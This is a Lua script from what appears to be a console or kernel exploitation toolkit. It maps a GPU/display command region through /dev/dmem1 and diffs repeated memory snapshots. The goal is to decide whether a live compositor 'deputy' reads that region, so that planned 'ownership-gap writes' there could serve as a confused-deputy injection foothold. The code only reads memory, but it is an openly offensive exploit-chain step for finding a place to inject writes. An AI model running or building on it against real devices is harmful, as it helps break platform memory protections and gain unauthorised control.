-- Liveness test for the offset-0 GPU/display command region.
-- If ANY qword changes across repeated snapshots, a live deputy (compositor/GPU) is reading/writing it
-- => our ownership-gap writes into it would be consumed by that deputy (confused-deputy foothold).
-- Non-destructive: read-only snapshots + diff.
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, munmap=73, set_chicken_switches=0x283, nanosleep=240 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local BAD=num(uint64("0xffffffffffffffff"))
local fd, ts

local function nsleep_ms(ms)
  memory.write_qword(ts, uint64(0))                 -- tv_sec
  memory.write_qword(ts+8, uint64(ms*1000000))      -- tv_nsec
  num(syscall.nanosleep(ts, 0))
end

function main()
  p("[LV] pid=%d",num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  ts=memory.alloc(0x20)
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  local SIZE=0x40000  -- 256KB
  local va=uint64(syscall.mmap(0,SIZE,3,num(uint64("0x12000001")),fd,uint64(0)))
  if num(va)==BAD or num(va)<=0 then p("[LV] map fail %s",errs()); return end
  p("[LV] offset0 mapped at %s, watching %d bytes over ~1.5s",hex(va),SIZE)

  local prev=memory.read_buffer(va,SIZE)
  local changed={}            -- offset -> true
  local samples=0
  for it=1,15 do
    nsleep_ms(100)
    local cur=memory.read_buffer(va,SIZE)
    samples=samples+1
    local n=#cur
    local i=1
    while i+7<=n do
      -- compare 8 bytes
      local diff=false
      for k=0,7 do if cur:byte(i+k)~=prev:byte(i+k) then diff=true break end end
      if diff then
        local off=i-1
        if not changed[off] then
          changed[off]=true
          local function q(s) local b1,b2,b3,b4,b5,b6,b7,b8=s:byte(i,i+7)
            return string.format("%02x%02x%02x%02x%02x%02x%02x%02x",b8,b7,b6,b5,b4,b3,b2,b1) end
          p("[LV] CHANGE +%#06x  %s -> %s", off, q(prev), q(cur))
        end
      end
      i=i+8
    end
    prev=cur
  end
  local nchg=0; for _ in pairs(changed) do nchg=nchg+1 end
  p("[LV] %d samples; %d distinct qword offsets changed", samples, nchg)
  if nchg==0 then p("[LV] VERDICT: offset-0 region is STATIC (dead init memory, not live-executed)")
  else p("[LV] VERDICT: offset-0 region is LIVE (deputy consumes it) -> injection candidate") end
  num(syscall.munmap(va,SIZE))
  p("[LV] done")
end
main()
